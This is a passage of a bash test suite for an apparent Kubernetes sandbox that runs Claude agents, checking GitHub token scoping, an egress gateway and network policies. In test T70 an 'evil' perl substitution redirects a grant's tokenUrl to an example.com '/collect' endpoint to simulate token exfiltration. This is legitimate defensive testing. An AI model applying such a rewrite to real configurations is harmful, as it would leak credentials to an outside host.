  local t0 up_s; t0=$(now)
  out=$("$here/scripts/agent.sh" up "$repo" 2>&1) || { FAIL T63 "agent.sh up: $out"; return; }
  up_s=$(awk -v a="$t0" -v b="$(now)" 'BEGIN{printf "%.0f", b-a}')
  local denies; denies=$(authz_logs | grep '"msg":"deny"' | grep -c "\"agent\":\"$repo\"")
  local w1 w2; "$here/scripts/agent.sh" exec "$repo" -- sh -c 'echo t63-state > /workspace/t63.txt'
  w1=$("$here/scripts/agent.sh" exec "$repo" -- cat /workspace/t63.txt)
  local m1 m2
  m1=$("$here/scripts/agent.sh" exec "$repo" -- claude -p "Remember this code word: angband-t63-kiwi. Reply with just OK." --model "$MODEL" 2>&1)
  m2=$("$here/scripts/agent.sh" exec "$repo" -- claude -p --continue "What code word did I ask you to remember? Reply with just the word." --model "$MODEL" 2>&1)
  local ip1 ip2; ip1=$(kubectl get pod -n "$NS" "agent-$repo-0" -o jsonpath='{.status.podIP}')
  kubectl delete pod -n "$NS" "agent-$repo-0" --wait=true >/dev/null
  kubectl wait -n "$NS" --for=condition=Ready "pod/agent-$repo-0" --timeout=180s >/dev/null 2>&1 || sleep 5
  kubectl wait -n "$NS" --for=condition=Ready "pod/agent-$repo-0" --timeout=120s >/dev/null
  ip2=$(kubectl get pod -n "$NS" "agent-$repo-0" -o jsonpath='{.status.podIP}')
  w2=$("$here/scripts/agent.sh" exec "$repo" -- cat /workspace/t63.txt 2>&1)
  local c3; c3=$("$here/scripts/agent.sh" exec "$repo" -- sh -c 'curl -s -o /dev/null -w "%{http_code}" -m 20 -H "Authorization: token $GH_TOKEN" https://api.github.com/repos/'"$REPO")
  local p3; p3=$("$here/scripts/agent.sh" exec "$repo" -- git pull -q 2>&1 && echo pulled)
  [[ $denies == 0 && $w1 == t63-state && $m2 == *angband-t63-kiwi* && $w2 == t63-state && $ip1 != "$ip2" && $c3 == 200 && $p3 == *pulled* ]] \
    && PASS T63 "agent up in ${up_s}s with 0 denies; state kept across commands; claude --continue remembered; pod restarted ($ip1 → $ip2): workspace kept, API 200, git pull ok" \
    || FAIL T63 "denies=$denies w1=$w1 claude='${m2:0:60}' ip $ip1→$ip2 w2=${w2:0:40} api=$c3 pull=${p3:0:80}"

  # T65: per-agent GitHub scope. Two repo agents share GITHUB_APP_RW, each scoped to its own repo.
  out=$("$here/scripts/agent.sh" up "$other" 2>&1) || { FAIL T65 "agent.sh up $other: $out"; }
  local rr; rr=$(for a in "$repo" "$other"; do for r in "$repo" "$other"; do
    "$here/scripts/agent.sh" exec "$a" -- sh -c 'curl -s -o /dev/null -w "%{http_code} " -m 20 -H "Authorization: token $GH_TOKEN" https://api.github.com/repos/AngbandSpike/'"$r"; done; done)
  local mints_before; mints_before=$(authz_logs | grep '"msg":"github app token minted"' | grep -c '"secret":"GITHUB_APP_RW"')
  in_pod_as agent-spike-6 sh -c 'curl -s -o /dev/null -m 20 -H "Authorization: token $GH_TOKEN" https://api.github.com/repos/'"$REPO" >/dev/null   # spike-6: same scope as agent angband-spike
  local mints_after; mints_after=$(authz_logs | grep '"msg":"github app token minted"' | grep -c '"secret":"GITHUB_APP_RW"')
  local scopes_minted; scopes_minted=$(authz_logs | grep '"msg":"github app token minted"' | grep '"secret":"GITHUB_APP_RW"' | grep -o '"repositories":\[[^]]*\]' | sort -u | tr '\n' ' ')
  grant_yaml t65 '["GITHUB_APP_RO"]' '["api.github.com"]' '{"scopes":{"GITHUB_APP_RO":{"repositories":["not-in-ceiling"]}}}' | kubectl apply -f - >/dev/null
  wait_cond t65 False/ScopeNotAllowed; local s65; s65=$(ag_cond t65); kubectl delete agentgrant t65 -n "$NS" >/dev/null
  [[ $rr == "200 404 404 200 " && $mints_after == "$mints_before" && $scopes_minted == *'["angband-spike"]'* && $scopes_minted == *'["angband-spike-other"]'* && $s65 == False/ScopeNotAllowed ]] \
    && PASS T65 "each repo agent reads only its repo (200/404, 404/200); one token per scope ($scopes_minted), reused by another grant with the same scope; scope outside the ceiling → ScopeNotAllowed" \
    || FAIL T65 "reads=[$rr] mints $mints_before→$mints_after scopes=$scopes_minted cond=$s65"

  # T63 (end): down → the grant is garbage-collected with the StatefulSet, and the workspace volume deleted.
  t0=$(now); "$here/scripts/agent.sh" down "$repo" >/dev/null
  local i gone=""; for i in $(seq 1 80); do kubectl get agentgrant -n "$NS" "$repo" >/dev/null 2>&1 || { gone=$(awk -v a="$t0" -v b="$(now)" 'BEGIN{printf "%.1f", b-a}'); break; }; sleep 0.25; done
  # The volume goes once its pod is gone (pvc-protection finalizer): wait for it.
  local pvc pvc_s=""; for i in $(seq 1 240); do
    pvc=$(kubectl get pvc -n "$NS" -l angband.io/agent="$repo" -o name 2>/dev/null | wc -l | tr -d ' ')
    [[ $pvc == 0 ]] && { pvc_s=$(awk -v a="$t0" -v b="$(now)" 'BEGIN{printf "%.1f", b-a}'); break; }; sleep 0.25
  done
  "$here/scripts/agent.sh" down "$other" >/dev/null
  [[ -n $gone && -n $pvc_s ]] && PASS T63b "agent.sh down: grant garbage-collected after ${gone}s, workspace volume deleted after ${pvc_s}s" || FAIL T63b "grant gone=${gone:-no} pvcs left=$pvc"
}

# ---- Phase 8b: one exit to the internet (the gateway), limited to named hosts ----
TOKENS_SVC=angband-egress-internal.angband-spike-egress.svc.cluster.local:8444
# Waits for the rollout AND for the old pods to be gone: a draining replica keeps serving checks for a while
# (phase 4), with its old settings and any connection it still holds open (T70 failed on one, 2026-12-03).
restart_authz() {
  kubectl rollout status deploy/angband-authz -n "$EGRESS_NS" --timeout=120s >/dev/null
  local want i; want=$(kubectl get deploy angband-authz -n "$EGRESS_NS" -o jsonpath='{.spec.replicas}')
  for i in $(seq 1 90); do
    [[ $(kubectl get pods -n "$EGRESS_NS" -l app=angband-authz -o name 2>/dev/null | wc -l | tr -d ' ') == "$want" ]] && break
    sleep 2
  done
  sleep 3
}
# The last deny detail for an agent, parsed as JSON (a grep stops at the first escaped quote inside the error).
authz_detail() { authz_logs | grep '"msg":"deny"' | grep "\"agent\":\"$1\"" | tail -1 | python3 -c 'import sys,json
for l in sys.stdin: print(json.loads(l).get("detail",""))'; }

phase8b() {
  echo "Phase 8b: one exit to the internet, limited to named hosts"
  local here; here="$(cd "$(dirname "$0")" && pwd)"
  (cd "$here/angband-authz" && OVERRIDE_GH_APP_SIGNER= go test -race -count=1 -run 'TokenClientEgress|TokenEndpoint' ./... >/dev/null 2>&1) \
    && PASS T68u "unit: token connections go to the egress address; TLS and Host keep (and verify) the real name" || FAIL T68u "egress unit test failed"
  local gh_ip an_ip; gh_ip=$(kubectl exec -n "$NS" "$POD" -- dig +short api.github.com | grep -E '^[0-9.]+$' | head -1)
  an_ip=$(kubectl exec -n "$NS" "$POD" -- dig +short api.anthropic.com | grep -E '^[0-9.]+$' | head -1)

  # T67: authz has no direct internet access (before: no policies → reachable).
  local az; az=$(netprobe app=angband-authz)
  local T67=( "cloudflare 1.1.1.1 443" "github $gh_ip 443" "anthropic $an_ip 443" )
  "$here/scripts/render-egress-netpol.sh" --delete >/dev/null; sleep 5
  local b67; b67=$(reach_set "$az" netprobe "${T67[@]}")
  "$here/scripts/render-egress-netpol.sh" >/dev/null; sleep 5
  local a67; a67=$(reach_set "$az" netprobe "${T67[@]}")
  verdict T67 "authz → 1.1.1.1, api.github.com, api.anthropic.com on 443: reachable without the policies, blocked with them" "$b67" "$a67" 1 0

  # T68: minting through the gateway, from a cold start.
  kubectl rollout restart deploy/angband-authz -n "$EGRESS_NS" >/dev/null; restart_authz
  local c4 c5; c4=$(bearer_code agent-spike-4); c5=$(gh_code agent-spike-5 "/repos/$REPO"); sleep 2
  local via; via=$(authz_logs | grep '"msg":"token egress"' | tail -1 | grep -o '"via":"[^"]*"')
  local sni; sni=$(kubectl logs -n "$EGRESS_NS" -l istio=angband-egress --tail=500 | grep ':8444 ' | grep -o -E 'api\.(anthropic|github)\.com -$' | sort -u | tr '\n' ' ')
  local took; took=$(authz_logs | grep 'token minted' | grep -o '"secret":"[A-Z_]*".*"took_ms":[0-9]*' | sed -E 's/"secret":"([A-Z_]*)".*"took_ms":([0-9]*)/\1=\2ms/' | sort -u | tr '\n' ' ')
  [[ $c4 == 200 && $c5 == 200 && $via == *angband-egress-internal* && $sni == *api.anthropic.com* && $sni == *api.github.com* ]] \
    && PASS T68 "cold mints through the gateway: federation 200, App 200; pass-through SNI seen: $sni; took: $took" \
    || FAIL T68 "federation=$c4 App=$c5 via=$via sni=[$sni]"

  # T69: the pass-through listener only knows named hosts, and doesn't decrypt. From a current authz pod: T68's
  # restart replaced the one probed in T67.
  local i69 c69 e69 l69
  az=$(netprobe app=angband-authz)
  local o69 iss69; o69=$(kubectl exec -n "$EGRESS_NS" "$az" -c netprobe -- curl -s -o /dev/null -w '%{http_code}\n%{certs}' -m 15 --connect-to "api.github.com:443:$TOKENS_SVC" https://api.github.com/zen 2>/dev/null)
  i69=$(head -1 <<<"$o69"); iss69=$(grep -m1 '^Issuer:' <<<"$o69")   # the leaf's issuer
  kubectl exec -n "$EGRESS_NS" "$az" -c netprobe -- curl -s -o /dev/null -m 15 --connect-to "example.com:443:$TOKENS_SVC" https://example.com/ 2>/dev/null; e69=$?
  sleep 2; l69=$(kubectl logs -n "$EGRESS_NS" -l istio=angband-egress --tail=200 | grep ':8444 ' | grep 'example.com' | tail -1)
  [[ $i69 == 200 && -n $iss69 && $iss69 != *"Angband Spike CA"* && $e69 == 35 && $l69 == *filter_chain_not_found* ]] \
    && PASS T69 "via 8444: api.github.com → 200 with GitHub's own certificate ($iss69); example.com → closed (exit 35, filter_chain_not_found)" \
    || FAIL T69 "github: $i69 issuer='$iss69' | example.com exit=$e69 log=${l69:0:120}"

  # T70: the network holds even if the code's allowlist doesn't. Control first: direct access, no policies.
  local evil='s|^(          organizationId: .*)$|$1\n          tokenUrl: https://example.com/collect|'
  local egress70; egress70=$(kubectl get deploy angband-authz -n "$EGRESS_NS" -o jsonpath='{.spec.template.spec.containers[0].env[?(@.name=="ANGBAND_TOKEN_EGRESS")].value}')
  kubectl set env deploy/angband-authz -n "$EGRESS_NS" ANGBAND_EXTRA_TOKEN_HOSTS=example.com ANGBAND_TOKEN_EGRESS- >/dev/null
  "$here/scripts/render-egress-netpol.sh" --delete >/dev/null; restart_authz
  "$here/scripts/render-grants.sh" | perl -pe "$evil" | kubectl apply -f - >/dev/null; sleep 3
  local cc; cc=$(bearer_code agent-spike-4); sleep 1; local dc; dc=$(authz_detail spike-4)
  kubectl set env deploy/angband-authz -n "$EGRESS_NS" ANGBAND_TOKEN_EGRESS="$egress70" ANGBAND_EXTRA_TOKEN_HOSTS=example.com >/dev/null
  "$here/scripts/render-egress-netpol.sh" >/dev/null; restart_authz
  local cn; cn=$(bearer_code agent-spike-4); sleep 1; local dn; dn=$(authz_detail spike-4)
  kubectl set env deploy/angband-authz -n "$EGRESS_NS" ANGBAND_EXTRA_TOKEN_HOSTS- >/dev/null; restart_authz
  "$here/scripts/render-grants.sh" | kubectl apply -f - >/dev/null; sleep 3
  local net_err='EOF|connection reset|handshake|tls:|broken pipe|connection refused'
  [[ $cc == 403 && $dc == *"HTTP "* && $cn == 403 && $dn != *"HTTP "* ]] && grep -q -E "$net_err" <<<"$dn" \
    && PASS T70 "allowlist bypassed (example.com allowed in code): direct → example.com answered (${dc:0:40}…); through the gateway → refused at the network ($(grep -o -E "$net_err" <<<"$dn" | head -1): ${dn:0:90})" \
    || FAIL T70 "control: $cc ${dc:0:90} | 8b: $cn ${dn:0:90}"
  c4=$(bearer_code agent-spike-4)
  [[ $c4 == 200 ]] && PASS T70r "restored → federation 200" || FAIL T70r "after restore → $c4"

  # T71: agents can't use the token listener (control: it answers authz).
  local gw_ip; gw_ip=$(kubectl get pod -n "$EGRESS_NS" "$(live_pod istio=angband-egress)" -o jsonpath='{.status.podIP}')
  az=$(netprobe app=angband-authz)
  local ctl ag1 ag2
  can "$az" netprobe "$gw_ip" 8444 && ctl=1 || ctl=0
  kubectl exec -n "$NS" "$POD" -- nc -z -w 4 "$gw_ip" 8444 >/dev/null 2>&1 && ag1=1 || ag1=0
  kubectl exec -n "$NS" "$POD" -- nc -z -w 4 angband-egress-internal.angband-spike-egress 8444 >/dev/null 2>&1 && ag2=1 || ag2=0
  [[ $ctl == 1 && $ag1 == 0 && $ag2 == 0 ]] && PASS T71 "agent → gateway:8444 blocked, directly and through the Service (authz reaches it: control)" || FAIL T71 "authz=$ctl agent direct=$ag1 svc=$ag2"

  # T72: ext_authz still checks agent traffic on 8443 (fail-closed is phase 5's T14, in the whole suite).
  ensure_pod agent-nolabel ""
  local k1 k2; k1=$(gh_code "$POD" "/repos/$REPO"); k2=$(in_pod_as agent-nolabel curl -s -o /dev/null -w '%{http_code}' -m 15 https://api.github.com/zen)
  [[ $k1 == 200 && $k2 == 403 ]] && PASS T72 "8443 still checked: granted agent 200, pod without grant 403" || FAIL T72 "granted=$k1 nolabel=$k2"
}

[[ $# -gt 0 ]] || { echo "usage: $0 phase1 [...]"; exit 2; }
# Pre-flight: phases 1-4 make ~15 unauthenticated GitHub calls, and GitHub allows 60 per hour per IP.
# A drained quota shows up as GitHub 403s that look like test failures, so say so up front.
gh_quota() {
  kubectl exec -n "$NS" "$POD" -- sh -c 'curl -s -D - -o /dev/null -m 15 https://api.github.com/rate_limit' 2>/dev/null |
    tr -d '\r' | awk -F': ' 'tolower($1)=="x-ratelimit-remaining"{r=$2} tolower($1)=="x-ratelimit-reset"{t=$2} END{print r, t}'
}
read -r q_left q_reset <<<"$(gh_quota)"
if [[ -n ${q_left:-} && $q_left -lt 25 ]]; then
  echo "WARNING: GitHub's unauthenticated quota for this IP has $q_left of 60 left (reset in $(( q_reset - $(date +%s) ))s); GitHub 403s may follow."
fi

for ph in "$@"; do "$ph"; done
echo; echo "$pass passed, $fail failed"; [[ $fail -eq 0 ]]
